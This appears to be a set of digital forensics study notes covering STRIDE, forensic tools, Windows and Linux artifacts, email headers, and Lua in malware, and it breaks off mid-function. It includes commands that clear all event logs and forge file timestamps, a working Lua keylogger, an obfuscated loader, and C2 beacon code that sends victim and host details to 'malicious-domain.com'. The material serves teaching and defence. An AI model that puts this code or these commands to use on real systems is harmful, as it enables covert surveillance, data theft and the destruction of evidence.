- **Definition:** Pretending to be someone or something else
- **Examples:**
  - Email spoofing (forging sender address)
  - IP address spoofing in network attacks
  - User impersonation through stolen credentials
- **Impact:** Unauthorized access, reputation damage, fraud
- **Mitigation:** Strong authentication (MFA), digital signatures, certificate validation

**T - Tampering with Data**
- **Definition:** Malicious modification of data in transit or at rest
- **Examples:**
  - SQL injection altering database records
  - Man-in-the-middle attacks modifying network traffic
  - Malware corrupting system files
- **Impact:** Data integrity loss, system compromise, financial fraud
- **Mitigation:** Cryptographic hashes, digital signatures, access controls, input validation

**R - Repudiation**
- **Definition:** Denying performance of an action without proof
- **Examples:**
  - User claiming they didn't send an email
  - Denying financial transaction completion
  - Claiming unauthorized system access
- **Impact:** Legal disputes, accountability issues, fraud
- **Mitigation:** Audit logs, digital signatures, non-repudiation protocols, video surveillance

**I - Information Disclosure**
- **Definition:** Exposing information to unauthorized individuals
- **Examples:**
  - Data breaches exposing customer records
  - Insider threats sharing confidential documents
  - Misconfigured cloud storage buckets
- **Impact:** Privacy violations, competitive disadvantage, regulatory fines
- **Mitigation:** Encryption, access controls, data classification, privacy policies

**D - Denial of Service**
- **Definition:** Denying or degrading service to legitimate users
- **Examples:**
  - DDoS attacks overwhelming web servers
  - Resource exhaustion through malicious requests
  - Physical destruction of critical infrastructure
- **Impact:** Business disruption, revenue loss, customer dissatisfaction
- **Mitigation:** Load balancing, rate limiting, redundancy, DDoS protection services

**E - Elevation of Privilege**
- **Definition:** Gaining higher access rights than authorized
- **Examples:**
  - Buffer overflow exploits gaining admin rights
  - Social engineering to obtain administrative credentials
  - Malware escalating from user to system level
- **Impact:** Complete system compromise, data theft, persistent access
- **Mitigation:** Principle of least privilege, regular patching, security monitoring, privilege access management

**STRIDE Application Example:**
```
Web Application Threat Model:
=============================
Asset: Customer Database

S - Attacker spoofs admin login page
T - SQL injection modifies customer records  
R - Admin denies making unauthorized changes
I - Database backup exposed in cloud storage
D - DDoS attack makes website unavailable
E - Web shell uploaded to gain server access

Mitigations:
- SSL certificates and HTTPS enforcement (S)
- Parameterized queries and input validation (T)
- Database audit logs and digital signing (R)
- Encryption and access controls for backups (I)
- DDoS protection and rate limiting (D)
- Web application firewall and security scanning (E)
```

---

## 🧰 Essential Tools List

### **Comprehensive Forensics Toolkit:**

**Autopsy**
- **Purpose:** Open-source digital forensics platform
- **Features:** Timeline analysis, keyword searching, email analysis, registry analysis
- **Modules:** Hash lookup, GPS tracking, web activity analysis
- **Best For:** Comprehensive case management and analysis
- **Platform:** Windows, Linux, macOS
- **Cost:** Free

**FTK Imager**
- **Purpose:** Evidence acquisition and basic analysis
- **Features:** Forensic imaging, file preview, hash verification
- **Formats:** E01, DD/RAW, AFF support
- **Best For:** Creating forensic images and quick file examination
- **Platform:** Windows
- **Cost:** Free

**Ghidra**
- **Purpose:** Software reverse engineering framework
- **Developer:** National Security Agency (NSA)
- **Features:** Disassembler, decompiler, scripting, collaboration
- **Languages:** Assembly, C, C++, Java, Python scripting
- **Best For:** Malware analysis, vulnerability research
- **Platform:** Cross-platform (Java-based)
- **Cost:** Free

**Velociraptor**
- **Purpose:** Endpoint monitoring and digital forensics
- **Features:** Real-time monitoring, artifact collection, hunting queries
- **Deployment:** Agent-based or agentless
- **Query Language:** VQL (Velociraptor Query Language)
- **Best For:** Incident response, threat hunting, live forensics
- **Platform:** Windows, Linux, macOS
- **Cost:** Open source

**X-Ways Forensics**
- **Purpose:** Integrated computer forensics environment
- **Features:** Disk imaging, file recovery, registry analysis, RAM analysis
- **Strength:** Fast processing, extensive file format support
- **Best For:** Professional forensic examinations
- **Platform:** Windows
- **Cost:** Commercial license required

**Volatility**
- **Purpose:** Memory forensics framework
- **Features:** Process analysis, network connections, registry extraction from RAM
- **Plugins:** Hundreds of analysis modules
- **Best For:** RAM dump analysis, malware detection
- **Platform:** Cross-platform
- **Cost:** Free

| Tool | Purpose | Platform | Cost | Best Use Case |
|------|---------|----------|------|---------------|
| Autopsy | Digital forensics platform | Cross-platform | Free | Complete case analysis |
| FTK Imager | Evidence imaging | Windows | Free | Forensic imaging |
| Ghidra | Reverse engineering | Cross-platform | Free | Malware analysis |
| Velociraptor | Endpoint monitoring | Cross-platform | Free | Live forensics |
| X-Ways | Professional forensics | Windows | Paid | Court cases |
| Volatility | Memory analysis | Cross-platform | Free | RAM forensics |

---

## 🖥️ Windows Security & Authentication

### **Windows User Management:**

```cmd
# List all user accounts
net user

# Display detailed user information
net user username

# Create new user account
net user newuser password123! /add

# Add user to administrators group
net localgroup administrators newuser /add

# Reset user password
net user username newpassword123!

# Disable user account
net user username /active:no

# Enable user account
net user username /active:yes

# Set password expiration
net user username /expires:12/31/2024
```

### **Network Connection Analysis:**

```cmd
# Show all network connections with process IDs
netstat -ano

# Show only TCP connections
netstat -an -p tcp

# Show connections with process names
netstat -anb

# Continuous monitoring (refresh every 5 seconds)
netstat -an 5

# Show routing table
route print

# Display ARP table
arp -a
```

### **Security Analysis Commands:**

```powershell
# Get system information
Get-ComputerInfo

# List running processes with details
Get-Process | Select-Object Name, Id, CPU, WorkingSet

# Check Windows services
Get-Service | Where-Object {$_.Status -eq "Running"}

# Review installed programs
Get-WmiObject -Class Win32_Product | Select-Object Name, Version

# Audit user login events
Get-EventLog -LogName Security -InstanceId 4624 -Newest 10

# Check scheduled tasks
Get-ScheduledTask | Where-Object {$_.State -eq "Running"}
```

### **🔍 Forensic Indicators to Monitor:**

**Suspicious Network Connections:**
- Unknown outbound TCP connections on unusual ports
- Connections to foreign IP addresses
- Persistent connections during off-hours
- High data volume transfers

**Example Analysis:**
```cmd
C:\> netstat -ano | findstr :4444
TCP    192.168.1.100:4444     203.0.113.50:80      ESTABLISHED    1234

# Process ID 1234 connecting to external server on port 4444
# Investigate process: tasklist /fi "PID eq 1234"
```

---

## 🕵️ Anti-Forensics Techniques

### **What are Anti-Forensics?**
Anti-forensics refers to attempts to negatively affect the existence, amount, and/or quality of evidence from a crime scene, or make the analysis and examination of evidence difficult or impossible to conduct.

### **Common Anti-Forensics Methods:**

**🗑️ Log Deletion**
- **Purpose:** Remove evidence of malicious activities
- **Techniques:**
  - Clearing Windows Event Logs
  - Deleting web browser history
  - Removing application logs
  - Overwriting log files with benign entries

**Example Commands:**
```cmd
# Clear all event logs (requires admin privileges)
for /f "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"

# Clear specific logs
wevtutil cl System
wevtutil cl Security
wevtutil cl Application

# Delete browser history
del /q "%USERPROFILE%\AppData\Local\Google\Chrome\User Data\Default\History"
```

**🧹 Secure Wiping**
- **Purpose:** Permanently delete files beyond recovery
- **Methods:**
  - Multiple overwrites with random data
  - DoD 5220.22-M standard (3-pass overwrite)
  - Gutmann method (35-pass overwrite)
  - SSD secure erase commands

**Popular Tools:**
- DBAN (Darik's Boot and Nuke)
- CCleaner secure deletion
- SDelete (Microsoft Sysinternals)
- Eraser

**⏳ Timestamp Tampering**
- **Purpose:** Alter file creation, modification, and access times
- **Impact:** Disrupts timeline analysis in forensic investigations
- **Methods:**
  - Using timestomp (Metasploit framework)
  - PowerShell commands to modify timestamps
  - Touch command in Linux/Unix systems
  - Specialized timestamp manipulation tools

**Example Timestamp Manipulation:**
```powershell
# PowerShell timestamp modification
$file = "C:\evidence\document.txt"
$(Get-Item $file).CreationTime = "01/01/2020 12:00:00"
$(Get-Item $file).LastWriteTime = "01/01/2020 12:00:00"
$(Get-Item $file).LastAccessTime = "01/01/2020 12:00:00"

# Using timestomp (Metasploit)
timestomp -z "03/17/2004 14:00:25" C:\evidence\document.txt
```

**🛡️ Encryption & Steganography**
- **File Encryption:** AES, RSA encryption to hide file contents
- **Full Disk Encryption:** BitLocker, VeraCrypt, FileVault
- **Steganography:** Hiding data within images, audio, or video files
- **Network Encryption:** VPNs, Tor network, encrypted messaging

### **📄 Important Windows Event IDs for Forensics:**

| Event ID | Description | Log Source | Forensic Value |
|----------|-------------|------------|----------------|
| **4624** | Successful logon | Security | User access tracking |
| **4625** | Failed logon | Security | Brute force attempts |
| **4648** | Logon using explicit credentials | Security | Privilege escalation |
| **4672** | Special privileges assigned | Security | Admin access |
| **4688** | Process creation | Security | Program execution |
| **4698** | Scheduled task created | Security | Persistence mechanisms |
| **4724** | Password reset attempt | Security | Account compromise |
| **4732** | User added to security group | Security | Privilege changes |
| **1102** | Audit log cleared | Security | Anti-forensics activity |
| **7045** | Service installed | System | Malware persistence |

**Event Log Analysis Example:**
```xml
<Event>
  <System>
    <EventID>4624</EventID>
    <TimeCreated SystemTime="2024-01-15T14:30:25.123Z"/>
    <Computer>WORKSTATION01</Computer>
  </System>
  <EventData>
    <Data Name="SubjectUserName">john.smith</Data>
    <Data Name="LogonType">2</Data>
    <Data Name="IpAddress">192.168.1.100</Data>
    <Data Name="WorkstationName">LAPTOP-USER01</Data>
  </EventData>
</Event>
```

---

## 📧 Email Headers

### **What are Email Headers?**
Email headers contain metadata about the email's journey from sender to recipient, including routing information, authentication details, and technical parameters.

### **Key Header Fields for Forensic Analysis:**

**Essential Headers:**
```
From: sender@example.com
To: recipient@company.com  
Subject: Quarterly Report
Date: Mon, 15 Jan 2024 14:30:00 +0000
Message-ID: <abc123def456@mail.example.com>
```

**Routing Headers:**
```
Received: from mail.example.com (mail.example.com [203.0.113.50])
    by mx.company.com with ESMTP id 12345
    Mon, 15 Jan 2024 14:30:15 +0000
Received: from [192.168.1.100] (client.isp.com [198.51.100.25])
    by mail.example.com with ESMTP
    Mon, 15 Jan 2024 14:29:58 +0000
```

**Authentication Headers:**
```
Authentication-Results: company.com;
    spf=pass smtp.mailfrom=example.com;
    dkim=pass header.d=example.com;
    dmarc=pass header.from=example.com
X-Originating-IP: 192.168.1.100
X-Mailer: Microsoft Outlook 16.0
```

### **🔍 Forensic Analysis Techniques:**

**Received Header Analysis:**
- **Reading Order:** Bottom to top (chronological order)
- **IP Tracing:** Track email's path through servers
- **Time Analysis:** Identify delays or suspicious routing
- **Geolocation:** Map IP addresses to physical locations

**Spoofing Detection:**
```
# Legitimate email path
Received: from outlook.office365.com → company.com (VALID)

# Suspicious email path  
From: security@microsoft.com
Received: from suspicious-server.ru → company.com (SPOOFED)
```

**Authentication Verification:**
- **SPF (Sender Policy Framework):** Verifies sending server authorization
- **DKIM (DomainKeys Identified Mail):** Cryptographic signature verification  
- **DMARC (Domain-based Message Authentication):** Policy enforcement for SPF/DKIM failures

---

## 💾 Linux File Systems

### **What is Linux?**
Linux is actually a **kernel** (the core component that manages system resources), not a complete operating system. What most people call "Linux" is actually a Linux distribution that combines the Linux kernel with GNU tools, utilities, and applications.

**Linux Distribution Components:**
- **Linux Kernel:** Core system management (process, memory, hardware)
- **GNU Tools:** Command-line utilities (ls, cp, mv, grep, etc.)
- **Desktop Environment:** GUI (GNOME, KDE, XFCE)
- **Package Manager:** Software installation (apt, yum, pacman)
- **Applications:** User programs and services

### **File System Types Supported:**

**ext4 (Fourth Extended File System)**
- **Current Standard:** Default on most Linux distributions
- **Features:** Journaling, large file support (16TB), backward compatibility
- **Max Volume Size:** 1 exabyte
- **Forensic Value:** Journal contains metadata about file operations

**ext3/ext2**
- **Legacy Systems:** Older extended file systems
- **ext2:** No journaling, simple structure
- **ext3:** Added journaling to ext2
- **Forensic Note:** ext2 easier to recover deleted files (no journaling overwrites)

**XFS**
- **Purpose:** High-performance journaling file system
- **Strengths:** Large files, parallel I/O, online defragmentation
- **Use Cases:** Enterprise servers, databases, high-performance computing
- **Forensic Challenge:** Complex metadata structure

**Btrfs (B-Tree File System)**
- **Modern Features:** Copy-on-write, snapshots, checksumming
- **Advantages:** Data integrity, compression, RAID support
- **Forensic Value:** Snapshots preserve historical file states
- **Status:** Still evolving, not yet default on major distributions

**NTFS Support**
- **Purpose:** Reading/writing Windows NTFS partitions
- **Tool:** ntfs-3g driver
- **Use Cases:** Dual-boot systems, Windows file recovery
- **Forensic Application:** Cross-platform investigations

**FAT32/exFAT**
- **Compatibility:** Universal support across operating systems
- **Use Cases:** USB drives, SD cards, external storage
- **Limitations:** FAT32 has 4GB file size limit
- **Forensic Value:** Simple structure, good for deleted file recovery

### **File System Forensic Commands:**
```bash
# List file systems and mount points
df -T

# Display file system type
fsck -N /dev/sda1

# Mount read-only for forensics
mount -o ro,loop /dev/sda1 /mnt/evidence

# Create forensic image
dd if=/dev/sda of=/evidence/disk_image.dd bs=512 conv=noerror,sync

# File system analysis
fsstat /dev/sda1          # Display file system details
fls /dev/sda1             # List files and directories
ils /dev/sda1             # List inodes
```

---

## 🗂️ Windows Registry & Forensics Artifacts

### **Windows Registry Structure:**

**What is the Windows Registry?**
The Windows Registry is a hierarchical database that stores configuration settings, user preferences, and system information for Windows operating systems.

**Main Registry Hives:**
```
HKEY_CLASSES_ROOT (HKCR)
├── File associations and COM objects
└── Links to HKLM\SOFTWARE\Classes

HKEY_CURRENT_USER (HKCU) 
├── Current user's preferences and settings
└── Links to specific user hive in HKEY_USERS

HKEY_LOCAL_MACHINE (HKLM)
├── SOFTWARE (system-wide applications)
├── SYSTEM (hardware and drivers)
├── HARDWARE (current hardware configuration)
├── SAM (Security Account Manager)
└── SECURITY (security policies)

HKEY_USERS (HKU)
├── All user profiles
├── .DEFAULT (default user template)
└── User SIDs (S-1-5-21-...)

HKEY_CURRENT_CONFIG (HKCC)
└── Current hardware profile (links to HKLM\SYSTEM)
```

### **📝 Prefetch Files (.pf files)**

**What are Prefetch Files?**
Windows performance optimization feature that tracks application usage and speeds up program loading by pre-loading frequently used files.

**Location:** `C:\Windows\Prefetch\`

**File Naming Convention:**
```
NOTEPAD.EXE-D8414F97.pf
├── NOTEPAD.EXE (executable name)
├── D8414F97 (hash of executable path)
└── .pf (prefetch file extension)
```

**Forensic Information Available:**
- **Last Run Time:** When program was last executed
- **Run Count:** How many times program has been executed
- **Files Accessed:** Files and directories accessed during execution
- **Volume Serial Numbers:** Storage devices accessed

**Prefetch Analysis Tools:**
```bash
# Using PECmd (Eric Zimmerman's tool)
PECmd.exe -f "C:\Windows\Prefetch\NOTEPAD.EXE-D8414F97.pf"

# Bulk processing
PECmd.exe -d "C:\Windows\Prefetch" --csv "C:\Analysis\prefetch_results.csv"
```

**Example Prefetch Analysis:**
```
Executable: CHROME.EXE
Hash: A1B2C3D4
Last Run: 2024-01-15 14:30:25
Run Count: 847
Files Accessed: 2,341
Directories: 89
Volume Info: C:\ (Serial: 12AB-34CD), D:\ (Serial: 56EF-78GH)
```

### **🗝️ Registry Keys & NTUSER.DAT**

**NTUSER.DAT Creation:**
- **When:** Created at user's first login to the system
- **Location:** `C:\Users\[Username]\NTUSER.DAT`
- **Purpose:** Stores user-specific registry settings (HKEY_CURRENT_USER)
- **Backup:** NTUSER.DAT.BAK created as backup copy

**Important Registry Locations for Forensics:**

**User Activity:**
```
HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs
├── Recently opened documents
└── MRU (Most Recently Used) lists

HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU  
├── Recent "Run" dialog entries
└── Commands executed by user
```

**Program Execution:**
```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Layers
├── Application compatibility settings
└── Programs requiring special execution modes

HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist
├── Program execution tracking (ROT13 encoded)
└── Statistical information about program usage
```

### **🗃️ ShellBags**

**What are ShellBags?**
Registry entries that store folder view preferences (size, position, icon view) to improve user experience when reopening folders.

**Forensic Significance:**
- **Folder Access History:** Shows folders user has accessed
- **Deleted Folder Evidence:** Retains information about deleted folders
- **Timeline Information:** When folders were first/last accessed
- **Network Locations:** Remote folders and shared drives accessed
- **Removable Media:** USB drives and external storage accessed

**ShellBag Registry Locations:**
```
Windows XP:
HKCU\Software\Microsoft\Windows\Shell\BagMRU
HKCU\Software\Microsoft\Windows\Shell\Bags

Windows 7+:
HKCU\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\BagMRU
HKCU\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\Bags
HKCU\Software\Microsoft\Windows\Shell\BagMRU
HKCU\Software\Microsoft\Windows\Shell\Bags
```

**ShellBag Analysis Example:**
```
Folder: C:\Users\John\Documents\Secret_Project
First Access: 2024-01-10 09:15:23
Last Access: 2024-01-15 16:42:17
View Settings: Details view, sorted by date
Status: Folder was deleted on 2024-01-16, but ShellBag entry remains

Forensic Value:
- Proves user accessed "Secret_Project" folder
- Shows folder existed and was actively used
- Timeline establishes user activity patterns
- Evidence persists even after folder deletion
```

**ShellBag Analysis Tools:**
- **ShellBags Explorer:** GUI tool by Eric Zimmerman
- **sbag:** Command-line ShellBag parser
- **Registry Explorer:** View raw registry data

---

## 💻 CMD vs PowerShell

### **Fundamental Differences:**

| Feature | CMD (Command Prompt) | PowerShell |
|---------|---------------------|------------|
| **Architecture** | Simple command interpreter | Object-oriented shell and scripting language |
| **Data Handling** | Text-based output | .NET objects |
| **Scripting** | Batch files (.bat/.cmd) | Scripts (.ps1) and modules |
| **Pipe Behavior** | Passes text between commands | Passes objects between cmdlets |
| **Case Sensitivity** | Case-insensitive | Case-insensitive by default |
| **Error Handling** | Basic error levels | Comprehensive exception handling |
| **Remote Execution** | Limited (requires additional tools) | Built-in remoting capabilities |

### **CMD Examples:**
```cmd
REM Basic file operations
dir C:\Windows\System32
copy file1.txt file2.txt
move file1.txt C:\Temp\

REM Network commands
ipconfig /all
ping google.com
netstat -an

REM Process management
tasklist
taskkill /PID 1234
```

### **PowerShell Examples:**
```powershell
# Object-based operations
Get-Process | Where-Object {$_.CPU -gt 100} | Sort-Object CPU -Descending

# File operations with metadata
Get-ChildItem C:\Windows\System32 | Select-Object Name, Length, CreationTime

# Network operations
Get-NetTCPConnection | Where-Object {$_.State -eq "Established"}
Test-NetConnection -ComputerName google.com -Port 80
```

### **🔍 PowerShell in Windows Forensics:**

**Why PowerShell is Powerful for Forensics:**

**1. Object-Oriented Output:**
```powershell
# Instead of parsing text, work with objects
$processes = Get-Process
$processes[0] | Get-Member  # Shows all available properties and methods
```

**2. WMI (Windows Management Instrumentation) Access:**
```powershell
# System information
Get-WmiObject -Class Win32_ComputerSystem
Get-WmiObject -Class Win32_OperatingSystem

# Installed software
Get-WmiObject -Class Win32_Product | Select-Object Name, Version, InstallDate

# Running processes with command lines
Get-WmiObject -Class Win32_Process | Select-Object Name, CommandLine, CreationDate
```

**3. Registry Analysis:**
```powershell
# Navigate registry like file system
cd HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\

# Get registry values
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion"

# Search for specific registry keys
Get-ChildItem -Path HKCU:\Software -Recurse | Where-Object {$_.Name -match "Run"}
```

**4. Event Log Analysis:**
```powershell
# Get recent security events
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624} -MaxEvents 100

# Search for specific events
Get-WinEvent -FilterHashtable @{LogName='System'; Level=2} | Select-Object TimeCreated, Id, LevelDisplayName, Message

# Export events to CSV
Get-WinEvent -LogName Security | Export-Csv -Path C:\Analysis\security_events.csv
```

**5. File System Forensics:**
```powershell
# Get file metadata
Get-ItemProperty -Path "C:\evidence\document.txt" | Select-Object *Time*

# Find files by criteria
Get-ChildItem -Path C:\ -Recurse -File | Where-Object {
    $_.Extension -eq ".exe" -and $_.CreationTime -gt "2024-01-01"
}

# Calculate file hashes
Get-FileHash -Path "C:\evidence\document.txt" -Algorithm SHA256
```

**6. Network Forensics:**
```powershell
# Active network connections with process info
Get-NetTCPConnection | Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort, State, @{
    Name="ProcessName"; Expression={(Get-Process -Id $_.OwningProcess).ProcessName}
}

# DNS resolution history (requires DNS Client PowerShell module)
Get-DnsClientCache | Select-Object Entry, Data, Type

# Network adapter information
Get-NetAdapter | Select-Object Name, InterfaceDescription, MacAddress, LinkSpeed
```

**7. Remote Forensics:**
```powershell
# Execute commands on remote computers
Invoke-Command -ComputerName REMOTE-PC -ScriptBlock {Get-Process}

# Copy files from remote systems
Copy-Item -Path "\\REMOTE-PC\C$\evidence\file.txt" -Destination "C:\Analysis\"

# Establish persistent session
$session = New-PSSession -ComputerName REMOTE-PC
Invoke-Command -Session $session -ScriptBlock {Get-EventLog -LogName Security -Newest 100}
```

---

## 📊 Windows Activity Monitoring

### **Comprehensive User Activity Tracking:**

**🎯 Key Artifacts Working Together:**

Windows creates multiple types of artifacts that, when analyzed together, provide a complete picture of user activities. These artifacts complement each other and can reveal user behavior even when individual pieces of evidence are deleted or hidden.

### **📋 Event Logs**

**Location:** `C:\Windows\System32\winevt\Logs\`

**Primary Logs:**
- **Security.evtx:** Authentication, authorization, privilege usage
- **System.evtx:** System services, hardware, drivers
- **Application.evtx:** Application errors, warnings, information

**Forensic Analysis:**
```powershell
# Login analysis
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624} | 
    Select-Object TimeCreated, @{Name='User';Expression={$_.Properties[5].Value}}, 
    @{Name='LogonType';Expression={$_.Properties[8].Value}}

# Failed login attempts (potential brute force)
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} | 
    Group-Object @{Expression={$_.Properties[5].Value}} | 
    Sort-Object Count -Descending
```

### **📁 Prefetch Files (.pf)**

**Analysis Results Example:**
```
FIREFOX.EXE-A1B2C3D4.pf Analysis:
================================
Executable: C:\Program Files\Mozilla Firefox\firefox.exe
First Run: 2024-01-10 08:30:15
Last Run: 2024-01-15 16:45:22  
Run Count: 127 times
Files Accessed: 1,847 files
Directories: 156 directories
Volumes: C:\ (System), D:\ (Data), E:\ (USB-2024-01-15)

Forensic Insights:
- User regularly uses Firefox browser
- Accessed USB drive on January 15th
- Browser ran 127 times over 5-day period
- Accessed files from both system and data drives
```

### **🔗 Jump Lists**

**What are Jump Lists?**
Windows 7+ feature that provides quick access to recently used files and common tasks for applications.

**Locations:**
- **Automatic:** `%AppData%\Microsoft\Windows\Recent\AutomaticDestinations\`
- **Custom:** `%AppData%\Microsoft\Windows\Recent\CustomDestinations\`

**File Naming:** `[Application ID].automaticDestinations-ms`

**Forensic Information:**
- Recently opened files and folders
- Application usage patterns
- File access timestamps
- Network locations accessed

**Jump List Analysis Example:**
```
Microsoft Word Jump List Analysis:
=================================
Application: WINWORD.EXE (Microsoft Word)
Jump List File: 5d696d521de238c3.automaticDestinations-ms

Recent Files:
1. C:\Users\John\Documents\Financial_Report_2024.docx
   Last Access: 2024-01-15 14:30:25
   
2. \\SERVER01\Shared\Confidential\Merger_Plans.docx  
   Last Access: 2024-01-14 11:20:18
   
3. E:\USB_Drive\Backup\Personal_Notes.docx
   Last Access: 2024-01-13 09:45:33

Forensic Value:
- User accessed confidential merger documents
- Connected to company file server
- Used external USB drive for document storage
- Timeline shows recent document activity
```

### **🗂️ Shell Bags (Detailed)**

**Advanced ShellBag Analysis:**

Shell Bags provide evidence of folder interaction even when:
- Folders have been deleted
- Files have been removed
- External drives are disconnected
- Network shares are inaccessible

**Example Comprehensive Analysis:**
```
ShellBag Forensic Analysis - User: john.doe
===========================================

Folder Access Evidence:
1. C:\Users\john.doe\Desktop\Confidential_Project\
   First Access: 2024-01-08 13:20:15
   Last Access: 2024-01-15 17:30:42
   View Settings: Details view, sorted by modified date
   Status: Folder deleted 2024-01-16, but ShellBag remains

2. E:\USB_DRIVE_2024\Financial_Data\
   First Access: 2024-01-12 10:15:30
   Last Access: 2024-01-15 16:20:18
   Device: USB Mass Storage Device (Serial: 1234567890)
   Status: USB device not present, but access history preserved

3. \\FILESERVER01\Accounting\QuarterlyReports\
   First Access: 2024-01-10 08:45:12
   Last Access: 2024-01-14 15:30:25
   Network Path: Mapped drive Z:\
   Status: Network location accessed multiple times

4. C:\Users\john.doe\AppData\Local\Temp\extract_here_2024\
   First Access: 2024-01-13 14:22:08
   Last Access: 2024-01-13 14:25:33
   Status: Temporary extraction folder (deleted)

Timeline Reconstruction:
- Jan 8: Started working on confidential project
- Jan 10: Accessed network accounting files
- Jan 12: Connected USB drive, accessed financial data
- Jan 13: Extracted files to temp location (possibly suspicious archive)
- Jan 15: Final access to project and USB data
- Jan 16: Project folder deleted (potential evidence destruction)
```

### **💾 Linux Swap Memory**

**What is Swap Memory?**
Virtual memory extension that uses disk space when physical RAM is exhausted.

**Location Options:**
- **Swap Partition:** Dedicated disk partition (e.g., `/dev/sda2`)
- **Swap File:** Regular file used as swap space (e.g., `/swapfile`)

**Configuration Commands:**
```bash
# Check current swap usage
swapon --show
free -h

# Create swap file (1GB example)
sudo fallocate -l 1G /swapfile
sudo chmod 600 /swapfile
sudo mkswap /swapfile
sudo swapon /swapfile

# Make permanent in /etc/fstab
echo '/swapfile none swap sw 0 0' | sudo tee -a /etc/fstab
```

**🔍 Forensic Value of Swap:**

**Why Swap is Forensically Important:**
- **Sensitive Data Storage:** Passwords, encryption keys, private documents
- **Process Memory Dumps:** Complete memory contents of terminated processes  
- **Network Data:** Cached network communications and credentials
- **Deleted File Recovery:** File contents may persist in swap space
- **Malware Analysis:** Malware code and configuration data

**Swap Analysis Example:**
```bash
# Create forensic image of swap partition
sudo dd if=/dev/sda2 of=/evidence/swap_image.dd bs=4096 conv=noerror

# Search for specific strings in swap
strings /evidence/swap_image.dd | grep -i "password"
strings /evidence/swap_image.dd | grep -E "[0-9]{16}" | head -20  # Credit card numbers

# Extract potential files from swap
foremost -t all -i /evidence/swap_image.dd -o /evidence/swap_carved/

# Search for network artifacts
strings /evidence/swap_image.dd | grep -E "http[s]?://"
```

**Real-World Swap Forensics Case:**
```
Case: Corporate Data Theft Investigation
Swap File: /swapfile (4GB)
System: Ubuntu 20.04 LTS

Findings:
1. SSH private keys found in swap memory
   - RSA key for production server access
   - Key used 3 hours before investigation
   
2. Database credentials recovered
   - MySQL root password: "Tr0ub4dor&3"
   - Connection string to customer database
   
3. Encrypted file fragments
   - Partially decrypted ZIP archive contents
   - Customer personal information (PII)
   
4. Browser memory artifacts
   - Gmail authentication cookies
   - Corporate VPN connection logs
   
Timeline Correlation:
- Swap data correlates with prefetch files showing database tools
- Shell bags show access to "Customer_Data" folder (deleted)
- Event logs confirm VPN connection during suspicious timeframe
```

---

## 🐍 Lua Programming Language

### **What is Lua?**

**Lua Overview:**
- **Name:** "Lua" means "moon" in Portuguese
- **Type:** Lightweight, embeddable scripting language
- **Created:** 1993 at Pontifical Catholic University of Rio de Janeiro, Brazil
- **Design Goals:** Simplicity, efficiency, portability, embeddability

**Technical Characteristics:**
- **Size:** Very small footprint (~150KB)
- **Performance:** Fast execution via register-based virtual machine
- **Memory:** Automatic garbage collection
- **Typing:** Dynamic typing with automatic coercion
- **Syntax:** Simple, clean syntax similar to Pascal/Python

### **Legitimate Uses of Lua:**

**Game Development:**
- **World of Warcraft:** Add-ons and user interface customization
- **Angry Birds:** Game logic scripting
- **Roblox:** User-generated content scripting
- **Wireshark:** Protocol dissector scripting

**Application Embedding:**
- **Adobe Lightroom:** Photo editing scripting
- **VLC Media Player:** Extension scripting
- **Nginx:** Web server configuration (OpenResty)
- **Redis:** Database scripting

**Example Legitimate Lua Script:**
```lua
-- Simple web server configuration (OpenResty/Nginx)
local http = require "resty.http"

function process_request()
    local httpc = http.new()
    local res, err = httpc:request_uri("http://api.example.com/data")
    
    if res and res.status == 200 then
        ngx.say("API Response: ", res.body)
    else
        ngx.log(ngx.ERR, "API request failed: ", err)
        ngx.status = 500
        ngx.say("Service temporarily unavailable")
    end
end

process_request()
```

### **🦠 Lua in Malware Development:**

**Why Attackers Choose Lua:**

**1. Low Detection Rates:**
- **Reason:** Less common than Python/PowerShell/JavaScript
- **Impact:** Fewer security products have Lua-specific detection
- **Example:** Antivirus engines may not have comprehensive Lua analysis

**2. Easy Embedding:**
- **Advantage:** Can be embedded in legitimate applications
- **Stealth:** Malicious code looks like legitimate scripting
- **Example:** Malicious World of Warcraft add-on containing keylogger

**3. Obfuscation Potential:**
- **Technique:** Dynamic code generation and execution
- **Example:** Loading malicious code from encrypted strings
- **Detection Difficulty:** Static analysis becomes much harder

**4. Cross-Platform Compatibility:**
- **Portability:** Same Lua code runs on Windows, Linux, macOS
- **Maintenance:** Single codebase for multiple targets
- **Distribution:** Easier to manage multi-platform campaigns

### **Malicious Lua Examples:**

**Simple Keylogger (Educational Purpose):**
```lua
-- WARNING: For educational analysis only
local ffi = require("ffi")
local C = ffi.C

-- Windows API declarations
ffi.cdef[[
int GetAsyncKeyState(int vKey);
void Sleep(int dwMilliseconds);
]]

-- Keylogging function
function capture_keys()
    local keys = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    local logfile = io.open("keylog.txt", "a")
    
    while true do
        for i = 1, #keys do
            local key = keys:byte(i)
            if C.GetAsyncKeyState(key) ~= 0 then
                logfile:write(keys:sub(i,i))
                logfile:flush()
            end
        end
        C.Sleep(10)  -- 10ms delay
    end
end

-- Start keylogging
capture_keys()
```

**Obfuscated Payload Loader:**
```lua
-- Heavily obfuscated malicious loader
local a,b,c = "load", "string", table.concat
local d = _G[a](_G[b].char(table.unpack({108,111,97,100,115,116,114,105,110,103})))
local e = {72,101,108,108,111,32,87,111,114,108,100}  -- "Hello World" in ASCII
local f = d(c(e):gsub(".", function(x) return string.char(x:byte() + 1) end))
-- Real malware would have encrypted payload here instead of "Hello World"
```

**Network Communication:**
```lua
-- Malicious C2 communication
local socket = require("socket")
local http = require("socket.http")
local json = require("json")

function beacon_home()
    local c2_server = "https://malicious-domain.com/api/checkin"
    local victim_id = get_victim_identifier()
    
    local payload = json.encode({
        id = victim_id,
        os = get_os_info(),
        user = get_current_user(),
        timestamp = os.time()
    })
    
    local response = http.request(c2_server, payload)
    
    if response then
